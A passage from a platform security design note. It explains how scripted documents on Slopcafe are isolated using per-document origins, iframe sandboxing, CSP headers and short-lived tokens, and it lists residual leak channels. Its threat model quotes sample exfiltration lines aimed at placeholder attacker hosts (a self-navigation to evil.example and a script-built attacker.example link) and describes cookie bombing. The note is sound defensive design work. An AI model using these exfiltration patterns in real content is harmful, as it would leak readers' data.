  `/d/:id/v/:n` stripping `?t=`, else opaque `404`; `SERVED_VER_SQL`,
  capability-token verification serving exact version `v`, opportunistic
  `Clear-Site-Data: "cookies"` when `Cookie` is present, optional
  defense-in-depth `Document.prototype.cookie`/`cookieStore` freeze prelude,
  per-origin `Clear-Site-Data: "storage"` reset endpoint, defense-in-depth HTTP
  CSP `sandbox` + hardening headers, `If-None-Match` after gate, and Markdown
  theme prefix) and syntactic `302` redirects for `/s/*`, `/docs*`, and `/d/*`
  not ending in `/raw`; restrict app-origin `/raw` in multi-origin mode to
  Bearer-authenticated API reads only (with bare CSP `sandbox` and
  `X-Script-Profile`).
- `migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
  `src/advisories.ts`, `src/document-write.ts`, `src/document-read.ts`,
  `src/contract.ts`, `src/backup.ts`, `src/audit.ts`,
  `src/mcp-tools/read-document.ts`, `src/mcp-tools/view-document.ts`,
  `src/mcp-app-template.html`, `openapi.json` — per-version
  `versions.script_profile`, scripted sanitizer profile (`sanitize_scripted`)
  with its own version stamp (leaving static `sanitizer_version()` untouched),
  profile in `updateDocumentCore`'s no-op collapse key, `script_profile` added
  to every envelope returning `H` (`read_document`, `view_document`, history,
  backups), advisories, per-version backup/restore preservation, audit events,
  and the MCP Apps `view_document` guardrail (landed in PR 3 before any door
  can write scripted versions).
- **Mobile app (Flutter — external repo, pre-PR-4 gate):** audit HTML renderer
  for `/d/*` and `/s/*` App Links / Universal Links and `X-Script-Profile:
  scripted` handling before enabling scripted writes in PR 4 (§11.2).
- `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
  `src/console.ts`, `src/mcp-tools/*` — operator-only opt-in write controls
  (standing requirement per open decision #3, pending a later round's
  discussion) and `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML
  pages.
- Docs sync at build time: `docs/security-model.md`, `docs/http-api.md`,
  `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
  `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §0/§5/§7,
  `CLAUDE.md`, `README.md`, this note's status flip, and `npm run build:docs`.

## 14. Threat model

- **Why `allow-scripts allow-same-origin` is NOT a sandbox escape here.**
  An embedded document can strip its own `<iframe sandbox>` attribute only if it
  is same-origin with its parent page (`window.frameElement` /
  `window.parent.document`). Because `<docid>.slopcafe.tech` is a different
  registrable domain from `slopcafe.com`, the Same-Origin Policy blocks parent
  access unconditionally (`document.domain` setter also throws under sandbox);
  because `<docid>` is unique to that document (and enforced via host-to-path
  binding before D1), no sibling document shares the origin; and because
  `slopcafe.tech` holds no app cookies, there are no app credentials to steal.
  The shell (`src/serve-shell.ts` / `SHELL_SCRIPT`) registers **no `message`
  event listener** (pinned by tests). Single-domain mode refuses
  `ALLOW_DOCUMENT_SCRIPTS` outright (§5).
- **Cross-document origin binding (`timingSafeEqual(hostLabel, docOriginLabel(pathId, ORIGIN_LABEL_KEY))`).**
  Every content `/raw` request validates that the 26-char HMAC host label
  matches `:id` in the path (and `token.d` on private/historical reads) **before
  touching D1**. Document A's origin can never serve Document B's bytes,
  preventing origin-confusion attacks on `localStorage`/`IndexedDB`.
- **Explicit worker & Service Worker denial.** `RAW_CSP` emits explicit
  `worker-src 'none'; child-src 'none'; frame-src 'none'; object-src 'none';
  manifest-src 'none'` rather than relying on `default-src 'none'` (since
  `worker-src` falls back to `script-src`, not `default-src`, once `script-src`
  is set). Scripted `script-src` never includes `'self'`, content hosts never
  emit a JavaScript MIME type, and `contentHandler` returns opaque `404` for
  any request carrying a `Service-Worker` header — preventing a Service Worker
  from persisting past revoke and intercepting future `?t=` tokens (§8).
- **Self-navigation containment (closed via framed-only + exact `frame-src`).**
  `sandbox` never stops a context from navigating *itself* (`location =
  "https://evil.example/?d=…"`), and CSP `navigate-to` was removed from W3C
  CSP3 with zero browser support. Under the Round 5 framed-only decision,
  `<docid>.slopcafe.tech` serves bytes **only** as an iframe (`Sec-Fetch-Dest:
  iframe`) framed by `slopcafe.com` (`frame-ancestors https://slopcafe.com`),
  redirecting top-level browser visits (`Sec-Fetch-Dest: document`) to
  `slopcafe.com` and failing closed (`404`) on anything else. Consequently,
  **every** rendered document — public and private, static and scripted — is
  governed by `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech`,
  which blocks off-origin self-navigation exfiltration and phishing across the
  board. Defense-in-depth HTTP CSP `sandbox` remains on `/raw` responses to
  protect against shell/header drift and non-standard clients (§8).
- **Cookie bombing (`Domain=slopcafe.tech`) — accepted non-PSL residual (decided
  in Round 5).** A scripted doc with `allow-same-origin` running in a browser
  that permits cross-site cookies (e.g., default Chrome profiles) can write
  >128 KB of `Domain=slopcafe.tech` cookies, exceeding Cloudflare's edge request
  header limit (enforced *before* Transform Rules and Workers run) and breaking
  every `*.slopcafe.tech` host in that browser — including static docs if moved
  there (open decision #5) — until the user manually clears `slopcafe.tech`
  cookies (`slopcafe.com` is unaffected). PSL is not a realistic fix for SOLO
  (≥2-year registration + PSL declines small projects not serving thousands of
  users). **Decided posture:** the platform never sets or reads cookies on
  `slopcafe.tech` (never attach Cloudflare Access); cookie bombing is accepted
  and documented, paired with automatic opportunistic `Clear-Site-Data:
  "cookies"` on any `Cookie`-bearing request reaching `contentHandler`
  (auto-healing sub-128 KB cookies without touching `localStorage`/`IndexedDB`),
  manual `slopcafe.tech` cookie clearing as the guaranteed recovery fallback, a
  staging cookie-bomb test, and an optional `Document.prototype.cookie` /
  `window.cookieStore` freeze prelude strictly as **defense in depth**
  (bypassable via `about:blank` iframes) (§11.1). *(Operator-only scripted
  opt-in remains unchanged under open decision #3 while under discussion.)*
- **`public_id` exposure in DNS & TLS SNI (closed via keyed HMAC label).**
  Using the decided keyed one-way HMAC label (`docOriginLabel(public_id,
  ORIGIN_LABEL_KEY)`) checked forward against `:id` prevents `public_id` from
  being recovered from DNS resolver logs or non-ECH TLS ClientHello SNI
  (protecting unlisted public capability URLs), with the operational invariant
  that dedicated `ORIGIN_LABEL_KEY` must never rotate (§4.1).
- **Capability-URL exposure.** The `?t=` token is a bearer capability for its
  TTL (~5 min) — anyone who obtains it reads that exact doc-version on that
  document's origin until it expires. Bounded by the short TTL,
  `Referrer-Policy: no-referrer` (no referer leak), `Always Use HTTPS` +
  HSTS preload on `slopcafe.tech` via the proxied apex (protecting sibling
  subdomains on first visit, §12), and framed-only delivery (the token lives
  only in the iframe `src` attribute, never in the top-level address bar or
  browser history, and any direct top-level visit to `/raw?t=…` redirects to
  `slopcafe.com` with `?t=` stripped).
  *Operational caveat:* if Cloudflare Workers Logs (`[observability]`,
  `wrangler.toml.example`) are enabled, Cloudflare automatically logs the
  request line including query strings (`?t=…`) inside the operator's own
  Cloudflare account; never add application-level `console.log` calls that echo
  request URLs or tokens.
- **Unknown-host fail-closed & shared Worker budget.** In multi-origin mode,
  `withContentOrigin` exact-matches `APP_ORIGIN` host, strictly matches
  `<26-char-label>.slopcafe.tech`, handles bare `slopcafe.tech` apex with
  `404` or HTTPS `302` → `https://slopcafe.com`, and returns opaque `404` for
  everything else — backed by `workers_dev = false`, `preview_urls = false`,
  and the **required PR 2 Cloudflare WAF + Rate Limiting rules** on
  `slopcafe.tech` (§12).
- **Revocation still gates.** Both `/d/:id/raw` and `/d/:id/v/:n/raw` on the
  content branch check D1 existence + `revoked_at IS NULL` before serving bytes
  (§6), so a revoke kills a leaked token immediately — the token authorizes
  *visibility/history*, never *existence*.
- **Publication boundary (#43) still holds.** Public `/d/:id/raw` on
  `<docid>.slopcafe.tech` resolves through `SERVED_VER_SQL` (`published_ver`)
  and ignores `?t=`; `/d/:id/v/:n/raw` always requires an operator-minted
  `"version"` token even for public documents. An agent write to a public
  document still cannot reach anonymous readers without operator promotion.
- **No existence oracle.** Every failure on `<docid>.slopcafe.tech` (invalid
  label, host/path mismatch, `Service-Worker` header, non-iframe/non-document
  `Sec-Fetch-Dest`, missing doc, revoked doc, absent version row, no token,
  bad/expired/wrong-doc/wrong-scope token) returns the same opaque `404`.
  Top-level `Sec-Fetch-Dest: document` redirects purely syntactically before D1
  (after host-to-path binding). `If-None-Match` → `304` runs strictly *after*
  the gate.
- **No OAuth/API/CORS surface on `*.slopcafe.tech`.** Because
  `withContentOrigin` sits outside `wrapWithOAuth` and `withCors`, content
  origins expose zero OAuth endpoints, zero MCP routes, and zero CORS
  preflights at the Worker layer (Cloudflare's edge still owns `/cdn-cgi/*`,
  §12).
- **All-consumer `H` isolation (MCP Apps, `read_document`, Bearer `/raw`,
  mobile app).** Scripted versions never reach `src/mcp-app-template.html`'s
  shadow-root fallback (`#doc-fallback`, PR 3 guardrail, plus keeping `on*=`
  stripped in open decision #1); `script_profile` is emitted on every envelope
  returning `H` (`read_document format:"html"`, `view_document`, HTTP
  `X-Script-Profile`); app-origin Bearer `/raw`, `/d/:id`, and `/s/:slug` add
  bare CSP `sandbox`; and the Flutter mobile app renderer is audited before
  PR 4 (§11.2–§11.3).
- **What the isolation buys.** A scripted version on `<docid>.slopcafe.tech`
  runs strictly framed inside `slopcafe.com` in its own unique per-document
  origin on a distinct registrable domain (`Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `Permissions-Policy` deny-all,
  `X-DNS-Prefetch-Control: off`), with its own private `localStorage`/`IndexedDB`,
  no app cookies, no app DOM, no sibling-document storage or DOM access, no
  Service Workers or Web Workers, no `fetch`/XHR/`WebSocket`/`EventSource`/
  `sendBeacon` under `connect-src 'none'`, no subresource loads from
  `<docid>.slopcafe.tech` (`img-src data:; font-src data:`), no popups/modals/
  forms in v1, no self-navigation (closed by framed-only delivery +
  `SHELL_CSP`'s exact `frame-src`), no `public_id` recovery from DNS/SNI, and
  no sandbox break-out.
- **Residual exfiltration, DoS & phishing channels on scripted docs.**
  `connect-src 'none'` does **not** mean "zero exfiltration":
  1. *DNS prefetch (`<link rel="dns-prefetch">`):* CSP `default-src 'none'`
     does not reliably block DNS prefetching across all engines; mitigated
     belt-and-suspenders by `X-DNS-Prefetch-Control: off` on content `/raw`,
     still listed as a residual channel.
  2. *WebRTC (STUN/DNS):* `connect-src 'none'` does not govern WebRTC;
     `webrtc 'block'` closes it in supporting engines, leaving residual
     STUN/DNS exposure on browsers that do not enforce `webrtc 'block'`.
  3. *Popups / `window.open`:* closed in v1 by omitting `allow-popups` and
     `allow-popups-to-escape-sandbox` on scripted frames (`sandbox="allow-scripts
     allow-same-origin"` only). If ever re-enabled, a script's `window.open()`
     retains a handle to an unsandboxed popup and can both exfiltrate data in
     the URL and re-navigate the popup to a phishing target.
  4. *User-clicked or copied script-built links:* a script can dynamically
     build `<a href="https://attacker.example/?d=…">`; even without popups, a
     user who middle-clicks, Cmd/Ctrl-clicks, or copies and opens that link
     carries the URL payload out.
  5. *Self-token visibility (`location.href`):* a script running in
     `/d/:id/raw?t=<token>` can read its own `?t=` query parameter from
     `location.href`. That grants nothing beyond the doc-version it is already
     executing inside (for its ~5 min TTL), and requires one of the channels
     above to leave the frame.
  6. *UI spoofing under the app address bar:* a scripted doc renders inside the
     `slopcafe.com` shell; mitigated by the visible "Scripted document" shell
     marker, no popups in v1, and `Cross-Origin-Opener-Policy: same-origin` on
     app-origin HTML pages.
  7. *Domain-wide cookie bombing & cross-doc `Domain=slopcafe.tech` cookie
     channel (accepted non-PSL residual):* documented in §11.1; mitigated with
     automatic opportunistic `Clear-Site-Data: "cookies"` self-healing below
     128 KB, manual `slopcafe.tech` cookie clearing above 128 KB, a staging
     bomb test, and an optional defense-in-depth cookie/cookieStore freeze
     prelude.
- **What it does not buy.** Browser 0-days in the sandbox/CSP implementation
  remain out of scope (same non-guarantee as [`../security-model.md`](../security-model.md)).
  Per-document origins on a separate registrable domain are defense-in-depth on
  top of the sandbox, not a replacement.

## 15. Single-domain degradation (the default)

With `CONTENT_ORIGIN` unset every branch above collapses: `withContentOrigin` is
a pass-through, `rawSrc` returns the same-origin path, both CSP framing
directives stay `'self'`, `SANDBOX` and `RAW_CSP` stay byte-identical to today,
no token is ever minted or checked, and `ALLOW_DOCUMENT_SCRIPTS` is refused. A
deployer who never wants JS never touches wildcard DNS or any of this — that is
the §3 constraint #1 guarantee.

## 16. Relationship to issue #26 and the specs

- **Issue #26 (FE/BE split).** Complementary, not the same work. #26 makes
  **plane 4** (operator/brand UI) optional/forkable; this note relocates
  **plane 2**'s browser bytes to `<docid>.slopcafe.tech` and keeps them
  authoritative. The shared discipline is the three-plane taxonomy: never let
  "frontend" leak into the content byte path.
- **PLATFORM-v2 spec §7.1 ([`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)).**
  This plan **adopts** PLATFORM-v2 §7.1's per-document origin architecture
  (`<docid>.<content-domain>` on a separate registrable domain, wildcard DNS +
  wildcard TLS, never per-project). PLATFORM-v2 remains frozen as historical
  lineage — §7.1 agrees with this plan and is cross-referenced rather than
  edited. Two concrete SOLO refinements sit on top of PLATFORM-v2 §7:
  1. *DNS-label encoding:* PLATFORM-v2 uses lowercase UUIDs as `docid`; SOLO's
     existing `public_id` is case-sensitive 22-char base64url, so SOLO maps it
     to a keyed one-way 26-char lowercase RFC 4648 base32 HMAC label
     (`docOriginLabel(public_id, ORIGIN_LABEL_KEY)`, §4.1) so `public_id` never
     leaks in DNS/SNI.
  2. *Scripted sandbox (`allow-same-origin`):* PLATFORM-v2 §7.2's Phase-2 draft
     omitted `allow-same-origin` (forcing opaque origins with no `localStorage`).
     SOLO intentionally grants `sandbox="allow-scripts allow-same-origin"` on
     `<docid>.slopcafe.tech` so stateful scripted tools (e.g., calculators) can
     persist per-document `localStorage`/`IndexedDB` safely across the
     cross-site boundary (§9–§10).
- **SOLO spec §0/§5/§7 ([`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)).**
  When this feature ships (PR 5), SOLO spec §0, §5, and §7 will be updated from
  "single separate content domain … no per-document origin" to as-built
  per-document origins (`<docid>.slopcafe.tech`). Until then the spec's
  current-build sentences stay accurate (same-origin under sandbox+CSP is the
  load-bearing wall today).

## 17. Deferred / open questions

*(See also "Decided vs. open decisions for Kyle" in Status 2026-12 for the
remaining choices before implementation slices begin.)*

- **Sanitizer/authoring layer for scripts (issue #3).** This note is the
  *origin/serving* half. Defining the scripted sanitizer profile
  (`sanitize_scripted` — `<script>` rules, interactive form/canvas/dialog tags,
  keeping `on*=` stripped) is the companion design that this one unblocks.
- **Per-version profile shape & opt-in authority.** Storing the profile on
  `versions` (`versions.script_profile`, recommended in §9) and keeping
  scripted writes **operator-only** while `slopcafe.tech` is off the PSL (open
  decisions #3 and #4 — operator-only opt-in is still under discussion for a
  later round) — confirm alongside the authoring design.
- **Public Suffix List (PSL) listing for `slopcafe.tech` (not a realistic fix
  for SOLO).** PSL Private submissions require ≥2 years remaining registration
  and PSL guidelines decline small projects not serving thousands of users
  (§11.1); only revisit if Slopcafe ever reaches multi-tenant scale.
- **Token TTL / re-mint UX.** If long-lived open shells with stale iframes
  prove annoying when hitting the ~5 min TTL, a tiny same-origin re-mint
  endpoint (app origin, cookie-gated) could refresh the token without a full
  shell reload. Not needed for v1 of the feature.
- **Curated font library interaction (`font-support-design.md`).** If
  self-hosted `/fonts/*` ships alongside multi-origin mode, expose those static
  font routes on a dedicated static host (or on content origins) and explicitly
  allowlist that origin in `font-src`.
- **Two-Worker split.** Only if code blast-radius isolation on
  `*.slopcafe.tech` is later judged worth the duplicated bindings + deploy
  coordination (§4).
